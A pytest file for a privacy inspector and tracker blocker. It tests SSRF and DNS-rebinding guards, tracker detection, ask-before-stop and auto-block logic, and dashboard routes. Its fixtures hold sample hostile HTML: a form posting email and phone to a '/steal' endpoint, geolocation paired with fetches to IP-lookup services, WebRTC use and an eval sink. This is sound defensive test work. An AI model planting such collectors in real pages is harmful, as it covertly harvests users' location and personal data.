"""Tests for deceptenv.engine.privacy_inspector and dashboard Ask-Before-Stop / Auto-Blocker APIs."""

from __future__ import annotations

import json
from io import BytesIO
from pathlib import Path
from typing import Any

import pytest

from deceptenv.engine.privacy_inspector import (
    BlockerManager,
    inspect_website_target,
    normalize_and_validate_url,
    scan_codebase_for_collectors,
)


def test_url_normalization_and_ssrf_guards(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(
        "socket.getaddrinfo",
        lambda host, port, **kw: [(2, 1, 6, "", ("93.184.216.34", port))],
    )
    url, host, ips = normalize_and_validate_url("www.example.com")
    assert url == "https://www.example.com"
    assert host == "www.example.com"
    assert ips == ["93.184.216.34"]

    # Cloud metadata IP must be blocked
    monkeypatch.setattr(
        "socket.getaddrinfo",
        lambda host, port, **kw: [(2, 1, 6, "", ("169.254.169.254", port))],
    )
    with pytest.raises(ValueError, match="link-local"):
        normalize_and_validate_url("https://metadata.example.com")

    # External host DNS-rebinding to 127.0.0.1 must be blocked
    monkeypatch.setattr(
        "socket.getaddrinfo",
        lambda host, port, **kw: [(2, 1, 6, "", ("127.0.0.1", port))],
    )
    with pytest.raises(ValueError, match="non-public"):
        normalize_and_validate_url("rebind.attacker.example")

    # Explicit localhost allowed cleanly
    u2, h2, ips2 = normalize_and_validate_url("http://localhost:8080")
    assert h2 == "localhost" and ips2 == ["127.0.0.1"]


def test_inspector_detects_location_ip_trackers_and_injection(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(
        "socket.getaddrinfo",
        lambda host, port, **kw: [(2, 1, 6, "", ("93.184.216.34", port))],
    )
    malicious_html = """
    <html>
      <head>
        <script src="https://www.google-analytics.com/analytics.js"></script>
        <script src="https://api.ipify.org?format=json"></script>
      </head>
      <body>
        <form action="https://collect.example.com/steal" method="POST">
          <input name="email" type="email" />
          <input name="phone" type="tel" />
        </form>
        <script>
          navigator.geolocation.getCurrentPosition(pos => fetch('https://ipinfo.io/json'));
          const pc = new RTCPeerConnection();
          eval("alert(1)");
        </script>
      </body>
    </html>
    """
    report = inspect_website_target(
        "https://tracker.example.com", code_snippet=malicious_html, allow_network=False
    )
    titles = {f["title"] for f in report["findings"]}
    assert any("Geolocation" in t for t in titles)
    assert any("WebRTC" in t for t in titles)
    assert any("IP" in t for t in titles)
    assert any("google-analytics.com" in t for t in titles)
    assert any("Dynamic Script Execution Sink" in t for t in titles)
    assert report["risk_level"] == "HIGH"
    assert report["resolved_ips"] == ["93.184.216.34"]
    assert all(f["prevention"] for f in report["findings"])


def test_blocker_ask_before_stop_vs_auto_block(tmp_path: Path) -> None:
    state_file = tmp_path / "blocker.json"
    mgr = BlockerManager(state_file)
    assert mgr.auto_block is False

    # Ask-before-stop mode puts detection into PENDING_PERMISSION
    res1 = mgr.register_detection(
        target="tracker.example.com",
        ips=["93.184.216.34"],
        data_types=["Location Tracking", "IP Address Collection"],
        findings=[{"prevention": "Block tracker.example.com"}],
        source="website_scan",
    )
    assert res1["action"] == "PENDING_PERMISSION"
    pending_id = res1["entry"]["id"]

    # User decides to STOP & block
    dec = mgr.decide(pending_id, "stop")
    assert dec["success"] is True
    assert dec["entry"]["status"] == "STOPPED"
    assert "93.184.216.34" in mgr.blocked_ips()
    assert "0.0.0.0 tracker.example.com" in mgr.export_rules_text()

    # Loopback IPs must stay exempt from active socket blocking
    res_local = mgr.register_detection(
        target="localhost",
        ips=["127.0.0.1"],
        data_types=["Location Tracking"],
        findings=[{"prevention": "Disable geolocation"}],
        source="website_scan",
    )
    mgr.decide(res_local["entry"]["id"], "stop")
    assert "127.0.0.1" not in mgr.blocked_ips()

    # User switches decision to CONTINUE (allow)
    dec2 = mgr.decide(pending_id, "continue")
    assert dec2["success"] is True
    assert dec2["entry"]["status"] == "CONTINUED"
    assert "93.184.216.34" not in mgr.blocked_ips()

    # Auto-Block mode immediately stops new collectors AND promotes existing pending
    pending_before = mgr.register_detection(
        target="pending.example.com",
        ips=["198.51.100.2"],
        data_types=["Location"],
        findings=[{"prevention": "Block"}],
        source="website_scan",
    )
    assert pending_before["action"] == "PENDING_PERMISSION"

    snap_promoted = mgr.set_auto_block(True)
    assert mgr.check_host_status("sub.pending.example.com") == "STOPPED"
    assert snap_promoted["pending"] == []

    res2 = mgr.register_detection(
        target="ipinfo.io",
        ips=["104.26.10.31"],
        data_types=["IP Address Collection"],
        findings=[{"prevention": "Block ipinfo.io"}],
        source="website_scan",
    )
    assert res2["action"] == "STOPPED"
    assert mgr.check_host_status("api.ipify.org") == "UNKNOWN"
    assert mgr.match_known_collector("www.google-analytics.com") is not None
    assert mgr.match_known_collector("api.ipify.org") is not None
    mgr.clear_all_rules()
    assert mgr.check_host_status("ipinfo.io") == "UNKNOWN"


def test_codebase_scan_catches_injected_tracker_and_clean_repo(tmp_path: Path) -> None:
    bad = tmp_path / "widget.js"
    bad.write_text(
        "navigator.geolocation.watchPosition(p => fetch('https://ipapi.co/json'));"
    )
    hits = scan_codebase_for_collectors(tmp_path)
    assert len(hits) == 1 and hits[0]["file"] == "widget.js"


def test_inspector_bounds_headers_and_pinned_fetch(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from http.client import HTTPMessage

    import deceptenv.engine.privacy_inspector as pi

    with pytest.raises(ValueError, match="maximum allowed length"):
        normalize_and_validate_url("https://example.com/" + ("a" * 2100))

    with pytest.raises(ValueError, match="maximum allowed size"):
        inspect_website_target("", code_snippet="x" * (260 * 1024), allow_network=False)

    monkeypatch.setattr(
        "socket.getaddrinfo",
        lambda host, port, **kw: [(2, 1, 6, "", ("93.184.216.34", port))],
    )

    class _FakeResp:
        def __init__(
            self, status: int, headers: list[tuple[str, str]], body: bytes
        ) -> None:
            self.status = status
            self._hdr_list = headers
            self.headers = HTTPMessage()
            for k, v in headers:
                self.headers.add_header(k, v)
            self._body = body

        def getheader(self, name: str) -> str | None:
            return self.headers.get(name)

        def getheaders(self) -> list[tuple[str, str]]:
            return self._hdr_list

        def read(self, n: int = -1) -> bytes:
            return self._body[:n] if n >= 0 else self._body

    class _FakeConn:
        calls = 0

        def __init__(self, *args: Any, **kwargs: Any) -> None:
            self.reqs: list[str] = []

        def request(
            self, method: str, path: str, headers: dict[str, str] | None = None
        ) -> None:
            _FakeConn.calls += 1

        def getresponse(self) -> _FakeResp:
            if _FakeConn.calls == 1:
                return _FakeResp(
                    302, [("Location", "http://redirected.example/login")], b""
                )
            return _FakeResp(
                200,
                [
                    ("Set-Cookie", "sid=abc"),
                    ("Content-Security-Policy", "script-src 'unsafe-inline'"),
                ],
                b"<html><body><script>navigator.sendBeacon('https://t.example');</script></body></html>",
            )

        def close(self) -> None:
            pass

    monkeypatch.setattr(pi, "_open_pinned_connection", lambda *a, **kw: _FakeConn())
    report = inspect_website_target("example.com", allow_network=True)
    assert report["fetch_status"] == "FETCHED"
    titles = {f["title"] for f in report["findings"]}
    assert "Unencrypted HTTP Website" in titles
    assert "Permissive CSP Policy" in titles
    assert any("Weak Cookie Flags" in t for t in titles)

    # World-writable blocker state file must be ignored cleanly on POSIX
    state_file = tmp_path / "blocker_untrusted.json"
    state_file.write_text('{"auto_block": true}')
    if hasattr(state_file, "chmod"):
        state_file.chmod(0o666)
        mgr = BlockerManager(state_file)
        assert mgr.auto_block is False


def _make_json_post(path: str, payload: dict[str, Any]) -> Any:
    from http.client import HTTPMessage

    from deceptenv.web import DashboardHandler

    raw = json.dumps(payload).encode("utf-8")
    handler = DashboardHandler.__new__(DashboardHandler)
    handler.path = path
    handler.command = "POST"
    handler.rfile = BytesIO(raw)
    handler.wfile = BytesIO()
    msg = HTTPMessage()
    msg["Host"] = "127.0.0.1:8080"
    msg["Origin"] = "http://127.0.0.1:8080"
    msg["Content-Type"] = "application/json"
    msg["Content-Length"] = str(len(raw))
    handler.headers = msg
    handler.requestline = f"POST {path} HTTP/1.1"
    handler.client_address = ("127.0.0.1", 9999)
    handler.request_version = "HTTP/1.1"
    handler._headers_buffer: list[bytes] = []
    handler.send_response = lambda code: setattr(handler, "_test_status", code)
    handler.send_header = lambda k, v: None
    handler.end_headers = lambda: None
    return handler


def test_dashboard_inspect_and_blocker_permission_routes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import deceptenv.web as web_mod
    from deceptenv.config import SecurityConfig

    cdir = tmp_path / ".deceptenv_canaries"
    cdir.mkdir()
    monkeypatch.setattr(
        web_mod, "_CACHED_CONFIG", SecurityConfig(canary_directory=cdir)
    )
    monkeypatch.setattr(web_mod, "_AUTH_TOKEN", None)
    monkeypatch.setattr(
        web_mod, "_CACHED_BLOCKER", BlockerManager(cdir / ".deceptenv_blocker.json")
    )

    h1 = _make_json_post(
        "/api/inspect",
        {
            "url": "http://localhost:8080",
            "code": "<script>navigator.geolocation.getCurrentPosition(()=>{})</script>",
        },
    )
    h1.do_POST()
    assert getattr(h1, "_test_status", None) == 200
    d1 = json.loads(h1.wfile.getvalue().decode("utf-8"))
    assert d1["success"] is True
    assert d1["decision"]["action"] == "PENDING_PERMISSION"
    pending_id = d1["decision"]["entry"]["id"]

    # Confirm user permission -> STOP
    h2 = _make_json_post("/api/blocker/decide", {"id": pending_id, "action": "stop"})
    h2.do_POST()
    assert getattr(h2, "_test_status", None) == 200
    d2 = json.loads(h2.wfile.getvalue().decode("utf-8"))
    assert d2["entry"]["status"] == "STOPPED"


def test_blocker_refresh_stopped_ips_and_ttl(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import deceptenv.engine.privacy_inspector as pi

    mgr = BlockerManager(tmp_path / "blocker_refresh.json")
    mgr.set_auto_block(True)
    mgr.register_detection(
        target="tracker.example.com",
        ips=[],
        data_types=["Third-Party Tracker"],
        findings=[{"prevention": "Block domain"}],
        source="website_scan",
    )

    calls: list[str] = []

    def _fake_resolve(host: str, port: int) -> list[str]:
        calls.append(host)
        return ["93.184.216.34"] if host == "tracker.example.com" else []

    monkeypatch.setattr(pi, "_validate_resolved_ips", _fake_resolve)
    ips1 = mgr.refresh_stopped_ips(ttl_seconds=60.0)
    assert "93.184.216.34" in ips1
    assert len(calls) == 1

    # Second call within TTL uses cache cleanly without duplicate DNS lookups
    ips2 = mgr.refresh_stopped_ips(ttl_seconds=60.0)
    assert "93.184.216.34" in ips2
    assert len(calls) == 1

    # Adding another STOPPED rule via decide() invalidates TTL cache
    mgr.set_auto_block(False)
    pend = mgr.register_detection(
        target="second.example.org",
        ips=[],
        data_types=["Tracker"],
        findings=[],
        source="website_scan",
    )
    mgr.decide(pend["entry"]["id"], "stop")
    mgr.refresh_stopped_ips(ttl_seconds=60.0)
    assert len(calls) >= 2
